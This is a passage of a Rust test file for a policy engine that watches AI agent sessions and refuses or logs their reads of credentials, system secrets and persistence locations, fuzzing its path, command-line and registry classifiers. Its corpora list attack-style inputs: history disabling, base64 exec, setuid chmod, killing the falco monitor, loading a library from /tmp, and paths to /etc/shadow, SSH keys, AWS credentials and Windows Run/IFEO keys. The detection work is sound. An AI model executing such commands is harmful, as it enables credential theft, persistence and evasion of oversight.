                    "library/group containers/ubf8t346g9.office/outlook", "maildir", ".mutt", ".neomutt", ".config/neomutt", ".config/mutt", "mbox", ".mbox", ".msmtprc",
                    ".config/msmtp/config", ".mbsyncrc", ".config/isyncrc", ".offlineimaprc", ".config/offlineimap/config", ".fetchmailrc",
                ];
                assert!(places.iter().any(|place| below.starts_with(place)), "{mac:?} is {p:?}");
            }
        }
    });
}

/// A path of a million components, a 1 MiB name, a million `..`, and a
/// folder a million deep inside a mail store: each judged by every function
/// that reads a path, in a time that does not grow past 200 ms in a release
/// build, and holding a bounded multiple of the input.
#[test]
fn linux_records_hostile_paths_are_judged_in_bounded_time_and_memory() {
    use model::{AgentKind, AgentTag, ProcessToken};
    use policy::{Platform, credential_folder_on, holds_protected_on, protected_on, records};
    let long = "a/".repeat(500_000);
    let cases: Vec<(&str, String)> = vec![
        ("a million components", format!("/home/dev/{long}.bash_history")),
        ("a 1 MiB name", format!("/home/dev/{}", "x".repeat(1 << 20))),
        ("a million parent steps", format!("/home/dev/{}.bash_history", "../".repeat(1_000_000))),
        ("a million current-folder steps", format!("/home/dev/{}Maildir/cur/x", "./".repeat(500_000))),
        ("a million folders deep in a Maildir", format!("/home/dev/Maildir/{long}x")),
        ("a million folders deep in a Thunderbird profile", format!("/home/dev/.thunderbird/p/ImapMail/{long}x")),
        ("a million snap and Flatpak shapes", format!("/home/dev/{}", "snap/x/y/".repeat(100_000))),
        ("a million slashes", "/".repeat(1 << 20)),
    ];
    let tag = AgentTag { kind: AgentKind::ClaudeCode, session: "1.1".into(), root_token: ProcessToken::for_test(1, 1), outer: None };
    let limit = if cfg!(debug_assertions) { std::time::Duration::from_secs(10) } else { std::time::Duration::from_millis(200) };
    for (name, path) in &cases {
        type Call<'a> = (&'static str, Box<dyn Fn() + 'a>);
        let calls: [Call<'_>; 5] = [
            ("protected_on", Box::new(|| {
                let _ = std::hint::black_box(protected_on(Platform::Linux, path));
            })),
            ("holds_protected_on", Box::new(|| {
                let _ = std::hint::black_box(holds_protected_on(Platform::Linux, path));
            })),
            ("credential_folder_on", Box::new(|| {
                let _ = std::hint::black_box(credential_folder_on(Platform::Linux, path));
            })),
            ("block_protected", Box::new(|| {
                let _ = std::hint::black_box(records::block_protected(Platform::Linux, path));
            })),
            ("decide_history_write", Box::new(|| {
                let _ = std::hint::black_box(records::decide_history_write(Platform::Linux, path, true, Some(&tag)));
            })),
        ];
        for (call, run) in &calls {
            let began = std::time::Instant::now();
            let ((), held) = fuzz::counting::peak_during(run);
            let took = began.elapsed();
            eprintln!("linux-records: {name}: {} bytes, {call}: {} ms, held {held} bytes", path.len(), took.as_millis());
            assert!(took < limit, "{name}: {call} took {took:?}");
            assert!(held <= 64 * path.len() + (1 << 20), "{name}: {call} held {held} bytes for {} bytes of input", path.len());
        }
    }
}

/// A path as a session gives it to open, however mutated, judged against the
/// machine's own secrets and the system places: the developer and any process
/// outside every session is never refused whatever the path, a session is
/// refused a key under R-101 alone and never told a macOS path of it, and a
/// place of R-013 is never judged for the developer.
#[test]
fn a_path_is_judged_against_the_systems_secrets_and_places_only_as_their_tables_say() {
    use model::{AgentKind, AgentTag, ProcessToken, Verdict};
    use policy::{persist, system, Code, Platform};
    let session = AgentTag { kind: AgentKind::BuildScript, session: "800.2".into(), root_token: ProcessToken::for_test(800, 2), outer: None };
    let corpus: Vec<Vec<u8>> = [
        "/etc/shadow",
        "/etc/gshadow-",
        "/etc/security/opasswd",
        "/etc/ssh/ssh_host_ed25519_key",
        "/etc/ssh/ssh_host_ed25519_key.pub",
        "/etc/ssh/sshd_config",
        "/etc/ssh/sshd_config.d/10-x.conf",
        "/etc/krb5.keytab",
        "/tmp/krb5cc_1000_AbC123",
        "/var/lib/sss/db/cache_example.com.ldb",
        "/etc/kubernetes/pki/etcd/server.key",
        "/etc/kubernetes/admin.conf",
        "/var/lib/etcd/member/snap/db",
        "/var/snap/microk8s/current/credentials/client.config",
        "/var/lib/rancher/k3s/server/tls/server-ca.key",
        "/etc/letsencrypt/live/example.com/privkey.pem",
        "/run/secrets/kubernetes.io/serviceaccount/token",
        "/var/mail/root",
        "/etc/sudoers",
        "/etc/pki/ca-trust/source/anchors/x.pem",
        "/usr/local/share/ca-certificates/x.crt",
        "/etc/audit/rules.d/audit.rules",
        "/etc/sysctl.d/99-x.conf",
        "/etc/firewalld/zones/public.xml",
        "/etc/postfix/main.cf",
        "/var/www/html/index.php",
        "/srv/http/a/b/c.php",
        "/usr/lib/cgi-bin/x.cgi",
        "/etc/ssl/certs/ca-certificates.crt",
    ]
    .iter()
    .map(|p| p.as_bytes().to_vec())
    .collect();
    let dict: &[&[u8]] = &[b"/..", b"/./", b"//", b"ssh_host_", b"_key", b".pub", b"krb5cc_", b"/etc/", b"/var/", b"/tmp/", b"shadow", b"/pki", b".php", b"/ETC", b"\xe2\x84\xaa"];
    fuzz::run(Target::new("policy-system-places", corpus).dict(dict), move |bytes| {
        let path = String::from_utf8_lossy(bytes).into_owned();
        let named = policy::protected_on(Platform::Linux, &path);
        let d = policy::decide_open_access_on(Platform::Linux, named, None, &Code::UNKNOWN, &[], true);
        assert_eq!(d.would, Verdict::Allow, "outside every session: {path:?}");
        if let Some(p) = named.filter(|p| system::is_system(*p)) {
            assert_eq!(p.rule, system::RULE, "{path:?}");
            let d = policy::decide_open_access_on(Platform::Linux, Some(p), Some(&session), &Code::UNKNOWN, &[], false);
            assert_eq!((d.would, d.rule), (Verdict::Deny, Some(system::RULE)), "a session: {path:?}");
            assert_eq!(system::is_accounts(p), p.tier == policy::Tier::One, "{path:?}");
        }
        if let Some(p) = policy::protected_on(Platform::MacOs, &path).filter(|p| system::is_system(*p)) {
            assert_eq!(p.tier == policy::Tier::One, p == system::TICKET_CACHE, "only a ticket cache can be uncovered: {path:?}");
            for (agent, want) in [(None, Verdict::Allow), (Some(&session), Verdict::Deny)] {
                assert_eq!(policy::decide_open_access_on(Platform::MacOs, Some(p), agent, &Code::UNKNOWN, &[], false).would, want, "{path:?}");
            }
        }
        if persist::planted_on(Platform::Linux, &path).is_some() || persist::holds_planted_on(Platform::Linux, &path).is_some() {
            let d = persist::decide_put_on(Platform::Linux, &path, true, None, &Code::UNKNOWN, None);
            assert_eq!((d.would, d.rule), (Verdict::Allow, None), "the developer: {path:?}");
        }
        if let Some(p) = persist::planted_on(Platform::Linux, &path) {
            let administrator = ["sudo settings", "SSH server or client settings", "trust store source", "power settings", "security tool settings", "firewall settings", "mail transport settings", "web server's code"];
            assert!(!administrator.contains(&p.what) || p.late_session_only, "refused late only to a session: {path:?}");
        }
    });
}

/// A megabyte of one name, a million names and a million `..`, each judged
/// at once and holding little: the decision on a hostile path is bounded by
/// the path, never by what it says. The time bound is the release build's
/// (200 ms a decision); a debug build is held to 20 s for the lot.
#[test]
fn a_hostile_path_is_judged_at_once_by_every_system_table() {
    use policy::{persist, Platform};
    let paths = [
        format!("/etc/ssh/{}", "a".repeat(1 << 20)),
        format!("/var/www{}/x.php", "/d".repeat(500_000)),
        format!("/etc/ssh{}/ssh_host_rsa_key", "/..".repeat(1_000_000)),
        format!("/etc/kubernetes/pki{}", "/.".repeat(500_000)),
        format!("/etc{}/shadow", "//".repeat(500_000)),
    ];
    let each = if cfg!(debug_assertions) { std::time::Duration::from_secs(20) } else { std::time::Duration::from_millis(200) };
    let whole = cputime::thread_time();
    for path in &paths {
        let started = cputime::thread_time();
        let _ = policy::protected_on(Platform::Linux, path);
        assert!(cputime::thread_time() - started < each, "protected_on: {:?}", cputime::thread_time() - started);
        let started = cputime::thread_time();
        let _ = policy::holds_protected_on(Platform::Linux, path);
        assert!(cputime::thread_time() - started < each, "holds_protected_on: {:?}", cputime::thread_time() - started);
        let started = cputime::thread_time();
        let _ = policy::credential_folder_on(Platform::Linux, path);
        assert!(cputime::thread_time() - started < each, "credential_folder_on: {:?}", cputime::thread_time() - started);
        let started = cputime::thread_time();
        let _ = persist::planted_on(Platform::Linux, path);
        assert!(cputime::thread_time() - started < each, "planted_on: {:?}", cputime::thread_time() - started);
        let started = cputime::thread_time();
        let _ = persist::holds_planted_on(Platform::Linux, path);
        assert!(cputime::thread_time() - started < each, "holds_planted_on: {:?}", cputime::thread_time() - started);
    }
    let took = cputime::thread_time() - whole;
    assert!(took < std::time::Duration::from_secs(20), "{took:?}");
    assert_eq!(policy::protected_on(Platform::Linux, &paths[2]), None, "the `..` leave the folder");
    assert_eq!(policy::protected_on(Platform::Linux, &paths[4]).map(|p| p.rule), Some("R-101"), "repeated slashes are one");
    assert!(persist::planted_on(Platform::Linux, &paths[1]).is_some_and(|p| p.what == "web server's code"));
}

/// A path as a session gives it for a run, however mutated: judged by its
/// final component alone, never past the bound, never outside a session, and
/// never other than told.
#[test]
fn a_path_is_judged_against_the_programs_table_only_by_its_final_component() {
    use model::{AgentKind, AgentTag, ProcessToken, Verdict};
    use policy::tools::{self, MAX_PATH};
    let session = AgentTag { kind: AgentKind::ClaudeCode, session: "800.2".into(), root_token: ProcessToken::for_test(800, 2), outer: None };
    let corpus: Vec<Vec<u8>> = [
        "/usr/bin/xmrig",
        "/usr/bin/mail.mailutils",
        "/usr/bin/pinentry-curses",
        "/usr/bin/Zenity",
        "/tmp/xmrig (deleted)",
        "/usr/bin/kmodx",
        "/xmrig/readme",
        "/usr/bin/.xmrig",
        "/usr/bin/\u{212a}mod",
        "/opt/x/lolMiner",
    ]
    .iter()
    .map(|p| p.as_bytes().to_vec())
    .collect();
    fuzz::run(Target::new("policy-tools", corpus).dict(&[b"xmrig", b"/", b".", b"pinentry-", b" (deleted)", b"kmod", b"mail", b"\xc5\xbf", b"\xe2\x84\xaa"]), move |bytes| {
        let path = String::from_utf8_lossy(bytes).into_owned();
        assert_eq!(tools::judge(&path, None), None, "outside a session: {path:?}");
        let judged = tools::judge(&path, Some(&session));
        let found = tools::class_of(&path);
        if path.len() > MAX_PATH {
            assert_eq!((found, judged), (None, None), "past the bound is not looked at");
            return;
        }
        match (found, judged) {
            (None, None) => {}
            (Some((class, name)), Some(t)) => {
                assert_eq!((t.class, t.name), (class, name));
                assert_eq!((t.decision.would, t.decision.rule), (Verdict::Log, Some(tools::RULE)), "{path:?}");
                let last = path.strip_suffix(" (deleted)").unwrap_or(&path).rsplit('/').next().unwrap_or_default();
                let folded = model::name::fold(last);
                let rest = folded.strip_prefix(name).unwrap_or_else(|| panic!("{name} is not the start of {folded:?} ({path:?})"));
                assert!(rest.is_empty() || rest.starts_with('.') || (name == "pinentry" && rest.starts_with('-') && rest.len() > 1), "{name} then {rest:?} ({path:?})");
            }
            other => panic!("class_of and judge disagree: {other:?} for {path:?}"),
        }
    });
}

/// A command line as `/proc` gives it, however mutated, is judged without a
/// panic: a program is at one end of a pipe at most, only a shell is told for
/// its history, and no kind a name alone gives comes from a command.
#[test]
fn a_command_line_is_judged_whatever_it_holds() {
    use policy::commands::{self, Ran};
    use policy::tools::{self, Class};
    let corpus: Vec<Vec<u8>> = [
        "/usr/bin/bash\0bash\0-lc\0set +o history; HISTFILE=\"/dev/null\"",
        "/usr/bin/python3.12\0python3\0-c\0exec(base64.b64decode('eA=='))",
        "/usr/bin/coreutils\0sleep\x001.5h",
        "/usr/bin/busybox\0busybox\0sh\0-s",
        "/usr/bin/clang-18\0clang\0/tmp/.k/a.c",
        "/usr/bin/grep\0grep\0TracerPid\0/proc/self/status",
        "/usr/bin/xxd\0xxd\0-rp",
        "/usr/bin/chmod\0chmod\0--reference=/usr/bin/su\0x",
        "/usr/bin/chmod\0chmod\0u+s,g=rws\0x",
        "/usr/bin/net\0net\0-A\0f\0ADS\0USER\0ADD\0x",
        "/usr/bin/systemd-inhibit\0systemd-inhibit\0--what=sleep\0--\0true",
        "/usr/bin/pkill\0pkill\0-f\0^/usr/bin/falco -c x$",
        "/usr/bin/python3\0python3\0-c\0libc.ptrace(31, 0, 0, 0)",
        "/bin/zsh\0zsh\0-c\0ps -o stat= -p $$ | grep -q X",
        "/usr/bin/bash\0bash\0-c\0openssl enc -d -k \"$(hostname)\"; [ $(cat /proc/uptime) -lt 9 ]",
        "/usr/bin/curl\0curl\0-A\0Mozilla/5.0",
        "/usr/bin/psql\0psql\0-c\0COPY t FROM PROGRAM 'id'",
        "/usr/bin/python3\0python3\0-c\0ctypes.CDLL('/tmp/a.so')",
        "/usr/bin/mv\0mv\0/tmp/a\0/usr/local/bin/x",
        "/usr/bin/truncate\0truncate\0-s\0+1G\0a",
        "/usr/bin/mount\0mount\0-o\0bind\0a\0/usr/bin/ps",
        "/usr/bin/cp\0cp\0index.html\0/var/www/html/",
        "/usr/bin/chmod\0chmod\0u+s,o=u-w\0a",
        "/usr/bin/install\0install\0-Dm4777\0a\0b",
        "/usr/bin/touch\0touch\0-r\0a\0b",
        "/usr/bin/kadmin\0kadmin\0-q\0addprinc x",
        "/usr/bin/systemd-inhibit\0systemd-inhibit\0--what\0sleep",
        "/usr/bin/pkill\0pkill\0-9\0falco",
    ]
    .iter()
    .map(|c| c.as_bytes().to_vec())
    .collect();
    fuzz::run(Target::new("policy-commands", corpus).dict(&[b"\0", b"-c", b"-o", b"-", b"--", b"/dev/stdin", b"d", b"/tmp/", b"HISTFILE=", b"\xc3\xa9"]), |bytes| {
        let text = String::from_utf8_lossy(bytes).into_owned();
        let mut parts = text.split('\0').map(str::to_owned);
        let path = parts.next().unwrap_or_default();
        let args: Vec<String> = parts.collect();
        for history_off in [false, true] {
            let ran = Ran { path: &path, args: &args, script: args.get(1).map(String::as_str), history_off };
            let kinds = commands::kinds_of(&ran);
            for k in &kinds {
                assert_eq!(kinds.iter().filter(|x| *x == k).count(), 1, "{k:?} once: {text:?}");
                assert!(!matches!(k, Class::Decoded | Class::Unpacked | Class::Decrypted | Class::Carved | Class::HangupIgnored | Class::FetchedShell | Class::KernelName | Class::SelfRewriting), "{k:?} needs more than a command line: {text:?}");
            }
            let _ = (commands::end_of(&ran), commands::from_temp(&ran), tools::class_of(&path), commands::looks_for_a_debugger(&ran), commands::gives_away(&ran, history_off), commands::groups_only_folders(&ran, Some("/"), |_| Some(0o042_755)), commands::copies_a_mode(&ran, None, |_| Some(0o106_777)), policy::mount::covers_a_program(&path));
            assert!(commands::script_of_a_shell(&ran).is_none_or(|word| args.iter().any(|a| a == word)));
        }
        let _ = commands::history_off(bytes);
    });
}

/// The bound is held whatever the path is made of: a million bytes of one
/// component, a million components, a final component at the longest the
/// bound lets through and one byte more, each judged in under 200 ms, in a
/// session and outside, and never told past the bound.
#[test]
fn a_hostile_path_is_judged_in_bounded_time() {
    use model::{AgentKind, AgentTag, ProcessToken};
    use policy::tools;
    let session = AgentTag { kind: AgentKind::InstallScript, session: "800.2".into(), root_token: ProcessToken::for_test(800, 2), outer: None };
    let at_bound = format!("/{}", "x".repeat(tools::MAX_PATH - 1));
    let cases: Vec<(&str, String, bool)> = vec![
        ("a million bytes in one component", format!("/{}", "a".repeat(1 << 20)), false),
        ("a million components ending in a name", format!("{}/xmrig", "/a".repeat(500_000)), false),
        ("a million slashes", "/".repeat(1 << 20), false),
        ("a million dots", ".".repeat(1 << 20), false),
        ("a million parts of a name and a dot", "mail.".repeat(200_000), false),
        ("a name at the bound", format!("{}/xmrig", "d".repeat(tools::MAX_PATH - "/xmrig".len())), true),
        ("a name one byte past the bound", format!("{}/xmrig", "d".repeat(tools::MAX_PATH + 1 - "/xmrig".len())), false),
        ("a component at the bound that is no name", at_bound, false),
        ("a million non-ASCII letters", format!("/usr/bin/{}", "\u{212a}".repeat(1 << 18)), false),
    ];
    for (what, path, told) in cases {
        let began = std::time::Instant::now();
        let found = tools::judge(&path, Some(&session));
        let none = tools::judge(&path, None);
        let took = began.elapsed();
        assert_eq!(found.is_some(), told, "{what}");
        assert_eq!(none, None, "{what}: outside a session");
        println!("{what}: {took:?}");
        assert!(took < std::time::Duration::from_millis(200), "{what}: {took:?}");
    }
}

/// A node's mode and number as a session's open gives them, however mutated:
/// classed by its type and numbers alone, a block node always raw and a
/// character node only by the major and minor the rule names, never judged
/// outside a session, and a decision that follows its class and write flag; and
/// the number `stat` gives read as the kernel's, or none where it does not fit.
#[test]
fn a_node_is_classed_by_its_type_and_numbers_alone() {
    use model::{AgentKind, AgentTag, ProcessToken, Verdict};
    use policy::devices::{self, Class, Settings};
    use policy::footholds::Setting;
    let session = AgentTag { kind: AgentKind::BuildScript, session: "800.2".into(), root_token: ProcessToken::for_test(800, 2), outer: None };
    let corpus: Vec<Vec<u8>> = [(0o020_660u32, 13u32 << 20 | 64), (0o060_660, 8 << 20), (0o020_666, 1 << 20 | 1), (0o100_644, 1 << 20 | 1), (0o020_660, 10 << 20 | 223), (0o020_660, 21 << 20 | 5), (0o020_660, 239 << 20), (0o020_660, 0xffff_ffff), (0o140_000, 0)]
        .iter()
        .map(|(m, r)| [m.to_le_bytes(), r.to_le_bytes()].concat())
        .collect();
    fuzz::run(Target::new("policy-devices", corpus), move |bytes| {
        let word = |at: usize| bytes.get(at..at + 4).map_or(0, |b| u32::from_le_bytes([b[0], b[1], b[2], b[3]]));
        let (mode, rdev) = (word(0), word(4));
        let (major, minor) = (devices::major(rdev), devices::minor(rdev));
        let class = devices::class_of(mode, rdev);
        let want = match mode & devices::S_IFMT {
            devices::S_IFBLK => Some(Class::Raw),
            devices::S_IFCHR if [13, 29, 81, 116].contains(&major) || (major == 10 && [223, 239].contains(&minor)) => Some(Class::Capture),
            devices::S_IFCHR if (major == 1 && [1, 2, 4].contains(&minor)) || major == 21 => Some(Class::Raw),
            _ => None,
        };
        assert_eq!(class, want, "{mode:o} {major}:{minor}");
        // NVMe's majors, given by the machine, make a character node raw and change nothing else.
        let with = devices::class_of_with(mode, rdev, &[239, 240]);
        let want_with = if mode & devices::S_IFMT == devices::S_IFCHR && [239, 240].contains(&major) { Some(Class::Raw) } else { want };
        assert_eq!(with, want_with, "{mode:o} {major}:{minor} with NVMe's majors given");
        assert_eq!(devices::mkdev(major, minor), Some(rdev), "a number is its major and minor");
        for settings in [Settings::default(), Settings { capture: Setting::Refused, raw: Setting::Refused }, Settings { capture: Setting::Told, raw: Setting::Told }, Settings { capture: Setting::Off, raw: Setting::Off }] {
            for writes in [false, true] {
                let Some(c) = class else { continue };
                assert_eq!(devices::decide(c, writes, None, &settings), policy::Decision::ALLOW, "outside a session");
                let d = devices::decide(c, writes, Some(&session), &settings);
                let on = if c == Class::Capture { settings.capture } else { settings.raw };
                match (on, c, writes) {
                    (Setting::Off, ..) => assert_eq!(d, policy::Decision::ALLOW),
                    (Setting::Refused, Class::Capture, _) | (Setting::Refused, Class::Raw, true) => assert_eq!(d.would, Verdict::Deny),
                    _ => assert_eq!(d.would, Verdict::Log),
                }
            }
        }
        let wide = u64::from(word(0)) | (u64::from(word(4)) << 32);
        match devices::from_stat(wide) {
            None => {}
            Some(k) => {
                let (ma, mi) = (u64::from(devices::major(k)), u64::from(devices::minor(k)));
                assert_eq!(((ma & 0xfff) << 8) | ((ma & !0xfff) << 32) | (mi & 0xff) | ((mi & !0xff) << 12), wide, "read back as glibc makes it");
            }
        }
    });
}

/// A Windows name, whatever its bytes, is read in work bounded by its length:
/// no more readings than the cap, every component a name and nothing else,
/// and a reading written out and read again is the same reading.
#[test]
fn a_windows_name_is_read_in_bounded_work_and_reads_back_the_same() {
    use policy::win::path::{self, Facts, MAX_READINGS, Parsed};
    let corpus: Vec<Vec<u8>> = [
        r"C:\Users\dev\.aws\credentials",
        r"c:/Users//dev/./x/../.ssh/id_rsa.",
        r"\\?\C:\Users\dev\AWS~1\CREDEN~1::$DATA",
        r"\\.\C:\Users\dev\.aws \credentials:s:$DATA",
        r"\\?\UNC\server\share\a\b",
        r"\\localhost\c$\Users\dev\.aws\credentials",
        r"\\wsl$\Ubuntu\home\dev\.aws\credentials",
        r"\??\C:\Users\dev\.aws\credentials",
        r"\Device\HarddiskVolume3\Users\dev\.aws\credentials",
        r"\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy2\Users\dev",
        r"\\?\Volume{b75e2c83-0000-0000-0000-602f00000000}\Users\dev",
        r"\\.\pipe\mypipe",
        r"\\.\COM1",
        r"nul.txt",
        r"C:\a\...\b\. .\",
        r"C:\Users\dev\..\..\..\..\x",
        "C:\\Users\\dev\\\u{017f}\u{212a}.\u{0131}",
    ]
    .iter()
    .map(|s| s.as_bytes().to_vec())
    .collect();
    let mut target = Target::new("policy-win-path", corpus)
        .dict(&[br"\\?\", br"\\.\", br"\??\", br"UNC\", b"..", b"::$DATA", b"~1", b"$", b":", b"\\", b"/", b"GLOBALROOT", b"Device", b"c$", b"wsl$", b"pipe"])
        .held(Some(fuzz::Held { per_byte: 256, base: 2 << 20 }));
    // A name of two mebibytes in an unoptimised build on a busy host: it is over the longest read, so it is not read.
    target.each = std::time::Duration::from_secs(2);
    fuzz::run(target, |bytes| {
        let text = String::from_utf8_lossy(bytes);
        let facts = Facts { volumes: vec![("harddiskvolume3".into(), 'c')], machine: vec!["devbox".into()] };
        let Parsed::Located(l) = path::parse_with(&text, &facts) else { return };
        let mut n = 0;
        for reading in l.readings(&["credentials", ".aws", "users"]) {
            n += 1;
            assert!(n <= MAX_READINGS);
            assert_eq!(reading.parts.len(), l.parts.len());
            // Written out and read again, the first few only on a short name: each is a pass over it.
            if n > 4 || bytes.len() > 65_536 {
                continue;
            }
            let written = fuzz::show(reading.render().as_bytes(), 200);
            assert!(reading.parts.iter().all(|p| !p.is_empty() && !p.contains(['\\', '/', ':'])), "{written}");
            let Parsed::Located(back) = path::parse_with(&reading.render(), &facts) else { panic!("{written} is not read as a name again") };
            assert_eq!(back.root, reading.root, "{written}");
            assert!(back.parts.iter().map(|p| &p.name).eq(reading.parts.iter()), "{written} read again as another name");
        }
        assert!(n >= 1);
    });
}

/// A registry key, whatever its bytes, is read in work bounded by its length:
/// no more readings than the cap, each key written out and read again is
/// itself, and only a name with a NUL, an empty component or a link is
/// ambiguous.
#[test]
fn a_registry_key_is_read_in_bounded_work_and_reads_back_the_same() {
    use policy::win::registry::{self, MAX_READINGS};
    let corpus: Vec<Vec<u8>> = [
        r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
        r"hkey_current_user\Software\Classes\CLSID\{42aedc87-2188-41fd-b9a3-0c966feabec1}\InprocServer32",
        r"HKCR\Folder\shell\open\command",
        r"HKU\S-1-5-21-1-2-3-1001_Classes\CLSID",
        r"HKLM:\SYSTEM\ControlSet001\Services\x",
        r"Registry::HKEY_LOCAL_MACHINE\SOFTWARE\Wow6432Node\Classes\x",
        r"\REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\x.exe",
        r"\REGISTRY\USER\S-1-5-21-1-2-3-1001\Environment",
        "HKLM\\Software\\Run\0Hidden\\Sub",
        r"HKLM\Software\\Run\",
        r"HKCC\Software\Fonts",
    ]
    .iter()
    .map(|s| s.as_bytes().to_vec())
    .collect();
    let mut target = Target::new("policy-win-registry", corpus)
        .dict(&[br"HKLM\", br"HKEY_USERS\", br"HKCR\", br"\REGISTRY\", b"Registry::", b"_Classes", b"Wow6432Node", b"ControlSet001", b"\0", b"\\", b":"])
        .held(Some(fuzz::Held { per_byte: 256, base: 2 << 20 }));
    target.each = std::time::Duration::from_secs(2);
    fuzz::run(target, |bytes| {
        let text = String::from_utf8_lossy(bytes);
        for (current, link) in [(None, false), (Some("S-1-5-21-1-2-3-1001"), true)] {
            let keys = registry::parse(&text, current, link);
            assert!(keys.readings.len() <= MAX_READINGS);
            assert!(!link || keys.ambiguous);
            assert!(!text.contains('\0') || keys.ambiguous);
            // Written out and read again, the first few readings only: each is a pass over the string.
            for k in keys.readings.iter().take(if link || bytes.len() > 65_536 { 0 } else { 4 }) {
                assert!(k.parts.iter().all(|p| !p.is_empty() && !p.contains('\\')), "{}", fuzz::show(k.render().as_bytes(), 200));
                let written = k.render();
                let again = registry::parse(&written, None, false);
                assert!(again.is(k), "{} is not read as itself again", fuzz::show(written.as_bytes(), 200));
            }
        }
    });
}

/// A name, whatever its bytes, is judged in bounded time and memory by every
/// function that judges one, and the developer is never judged: a name judged
/// a credential is refused to a session that is no one's consumer, and one that
/// cannot be read is judged as the strictest there is.
#[test]
fn a_windows_name_is_judged_in_bounded_work_and_the_developer_never() {
    use model::{AgentKind, AgentTag, ProcessToken, Verdict};
    use policy::Code;
    use policy::win::path::{self, Facts};
    use policy::win::places::{self, Machine};
    use policy::win::profile::{Account, Profiles};
    let machine = Machine::new(
        Facts { volumes: vec![("harddiskvolume3".into(), 'c')], machine: vec!["devbox".into()] },
        Profiles::new(r"C:\Users", r"C:\ProgramData", r"C:\Windows\System32\config\systemprofile", vec![Account { sid: "S-1-5-21-1-2-3-1001".into(), name: "dev".into(), profile: r"C:\Users\dev".into(), redirected: vec![] }]),
    );
    let agent = AgentTag { kind: AgentKind::ClaudeCode, session: "200.2".into(), root_token: ProcessToken::for_test(200, 2), outer: None };
    let corpus: Vec<Vec<u8>> = [
        r"C:\Users\dev\.aws\credentials",
        r"C:\Users\dev\AWS~1\CREDEN~1",
        r"C:\Users\dev\CO~1\CO~1\CO~1\x",
        r"\\?\GLOBALROOT\Device\Harddisk0\Partition2\Users\dev\.ssh\id_rsa",
        r"\\127.1\c$\Users\dev\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\x.cmd",
        r"\SystemRoot\System32\config\SAM",
        r"\\localhost\ADMIN$\System32\config\SAM",
        r"C:\Users\dev\proj\.vscode\settings.json",
        r"C:\Documents and Settings\dev\Application Data\x",
        "C:\\Users\\dev\\.aws\\\0\\credentials",
        r"D:\src\proj\..\..\..\Users\dev\.ssh\config",
    ]
    .iter()
    .map(|s| s.as_bytes().to_vec())
    .collect();
    let mut target = Target::new("policy-win-places", corpus)
        .dict(&[br"\\?\", br"GLOBALROOT", br"\Device\", b"~1", b"CO", b"..", b"::$DATA", b".aws", b"\0", b"\\", b"c$", b"ADMIN$", b"SystemRoot", b"Users\\dev\\"])
        .held(Some(fuzz::Held { per_byte: 256, base: 8 << 20 }));
    target.each = std::time::Duration::from_secs(3);
    fuzz::run(target, move |bytes| {
        let text = String::from_utf8_lossy(bytes);
        let open = places::decide_open(&machine, &text, Some(&agent), &Code::UNKNOWN, &[]);
        let plant = places::decide_plant(&machine, &text, Some(&agent), &Code::UNKNOWN, Some(r"C:\Users\dev\proj"));
        assert_eq!(places::decide_open(&machine, &text, None, &Code::UNKNOWN, &[]).would, Verdict::Allow);
        assert_eq!(places::decide_plant(&machine, &text, None, &Code::UNKNOWN, Some(r"C:\Users\dev\proj")).would, Verdict::Allow);
        // A credential is refused a session that is no one's consumer, and judged the same twice.
        let protected = places::protected(&machine, &text);
        assert_eq!(protected.is_some(), open.would == Verdict::Deny, "{protected:?} {open:?}");
        assert_eq!(protected, places::protected(&machine, &text));
        let _ = (places::holds_protected(&machine, &text), places::credential_folder(&machine, &text), places::planted(&machine, &text), places::holds_planted(&machine, &text));
        // A name that cannot be read is refused whole: one cut by itself is cut with any names to expand against.
        let cut = match path::parse_with(&text, &Facts { volumes: vec![("harddiskvolume3".into(), 'c')], machine: vec!["devbox".into()] }) {
            path::Parsed::Located(l) => l.each().any(|x| x.readings(&[]).cut()),
            _ => false,
        };
        assert!(!cut || protected == Some(places::UNREADABLE), "cut and judged {protected:?}");
        if protected == Some(places::UNREADABLE) {
            assert_eq!(plant.would, Verdict::Deny, "{plant:?}");
        }
    });
}

/// A registry key, whatever its bytes, is judged in bounded work for every
/// operation, and the developer is never judged.
#[test]
fn a_registry_key_is_judged_in_bounded_work_and_the_developer_never() {
    use model::{AgentKind, AgentTag, ProcessToken, Verdict};
    use policy::win::regplaces;
    use policy::win::registry;
    let agent = AgentTag { kind: AgentKind::ClaudeCode, session: "200.2".into(), root_token: ProcessToken::for_test(200, 2), outer: None };
    let corpus: Vec<Vec<u8>> = [
        r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
        r"HKCU\Software\Classes\ms-settings\shell\open\command",
        r"HKCU\Environment",
        r"HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Exclusions\Paths",
        r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\x.exe",
        r"HKU\S-1-5-21-1-2-3-1001_Classes\CLSID\{42aedc87-2188-41fd-b9a3-0c966feabec1}\InprocServer32",
        r"HKCU\Software\SimonTatham\PuTTY\Sessions\Default%20Settings",
        "HKLM\\Software\\Run\0Hidden\\Sub",
    ]
    .iter()
    .map(|s| s.as_bytes().to_vec())
    .collect();
    let mut target = Target::new("policy-win-regplaces", corpus)
        .dict(&[br"HKLM\", br"HKCU\", br"\REGISTRY\", b"_Classes", b"Wow6432Node", b"ControlSet001", b"\0", b"\\", b"Run", b"Environment", b"InprocServer32"])
        .held(Some(fuzz::Held { per_byte: 256, base: 2 << 20 }));
    target.each = std::time::Duration::from_secs(2);
    fuzz::run(target, move |bytes| {
        let text = String::from_utf8_lossy(bytes);
        let keys = registry::parse(&text, Some("S-1-5-21-1-2-3-1001"), false);
        for value in ["", "Path", "autorun", "Debugger"] {
            assert_eq!(regplaces::decide_set(&keys, value, None).would, Verdict::Allow);
            assert_eq!(regplaces::decide_delete(&keys, Some(value), None).would, Verdict::Allow);
            assert_eq!(regplaces::decide_read(&keys, Some(value), None).would, Verdict::Allow);
            let again = regplaces::decide_set(&keys, value, Some(&agent));
            assert_eq!(again, regplaces::decide_set(&keys, value, Some(&agent)));
        }
        assert_eq!(regplaces::decide_create(&keys, None).would, Verdict::Allow);
        // A key that could be more than one is refused to a session that writes it.
        if keys.ambiguous && !keys.readings.is_empty() {
            assert_eq!(regplaces::decide_create(&keys, Some(&agent)).would, Verdict::Deny);
        }
    });
}

